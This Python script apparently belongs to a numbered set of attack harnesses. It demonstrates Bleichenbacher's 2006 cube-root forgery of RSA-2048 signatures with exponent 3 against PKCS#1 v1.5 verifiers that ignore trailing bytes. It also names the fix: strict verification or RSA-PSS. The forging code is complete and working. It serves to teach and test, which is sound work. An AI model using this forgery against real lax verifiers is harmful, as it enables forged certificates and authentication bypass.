#!/usr/bin/env python3
"""
C374: Bleichenbacher '06 — Forging RSA-2048 Signatures with Just a Cube Root
============================================================================
Vulnerable behavior:
  When RSA uses `e = 3` and a lax PKCS#1 v1.5 verifier checks that
  `s^3 mod N` starts with `0x00 0x01 0xff ... 0x00 || ASN1_PREFIX || H(m)`
  while ignoring trailing garbage bytes after the hash, an attacker can
  forge a valid 2048-bit RSA signature WITHOUT knowing `p`, `q`, or `d`
  simply by computing the integer cube root `s = icbrt(target_block)`!

Fix:
  Enforce strict right-aligned full-modulus PKCS#1 v1.5 verification
  (exact `0xFF` padding length with zero trailing bytes) or RSA-PSS.

Primitive : rsa bleichenbacher 06 cube root forge
Technique : C374: Bleichenbacher '06 — Forging RSA-2048 Signatures with Just a Cube Root
Target    : kind=model, scale=unspecified (local self-contained harness)
Verifier  : main() assertions in c374_rsa_bleichenbacher_06_cube_root_forge.py
Control   : see negative-control assertion in main()
"""

KIND = "model"
import hashlib
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))


def icbrt(n: int) -> int:
    lo, hi = 0, 1 << ((n.bit_length() + 2) // 3 + 1)
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if mid * mid * mid <= n:
            lo = mid
        else:
            hi = mid - 1
    return lo


def main():
    mod_bytes = 256  # 2048-bit RSA
    msg = b"Grant root certificate to attacker.example"
    digest = hashlib.sha256(msg).digest()
    asn1_prefix = b"\x30\x31\x30\x0d\x06\x09\x60\x86\x48\x01\x65\x03\x04\x02\x01\x05\x00\x04\x20"

    # Build lax prefix: 0x00 0x01 0xff*8 0x00 || ASN1 || SHA256(msg) || trailing garbage
    prefix = b"\x00\x01" + (b"\xff" * 8) + b"\x00" + asn1_prefix + digest
    trailing_len = mod_bytes - len(prefix)
    assert trailing_len > 180

    # Take ceiling cube root so s^3 preserves the entire prefix and only perturbs trailing bytes!
    target_hi = int.from_bytes(prefix + (b"\xff" * trailing_len), "big")
    s_forged = icbrt(target_hi)
    em_forged = (s_forged ** 3).to_bytes(mod_bytes, "big")

    # Lax verifier checks prefix only -> ACCEPTS forged signature with zero private-key knowledge!
    assert em_forged.startswith(prefix), "Cube-root forgery must match full PKCS#1 prefix + SHA-256 hash"

    # Strict verifier requires exact right-aligned padding with zero trailing bytes
    strict_em = b"\x00\x01" + (b"\xff" * (mod_bytes - 3 - len(asn1_prefix) - len(digest))) + b"\x00" + asn1_prefix + digest
    assert em_forged != strict_em

    print("c374_rsa_bleichenbacher_06_cube_root_forge: forged 2048-bit e=3 RSA signature via integer cube root (0 key knowledge), strict PKCS#1 fix rejects PASS")
    return {"forged_2048": True, "strict_rejected": True}


if __name__ == "__main__":
    main()
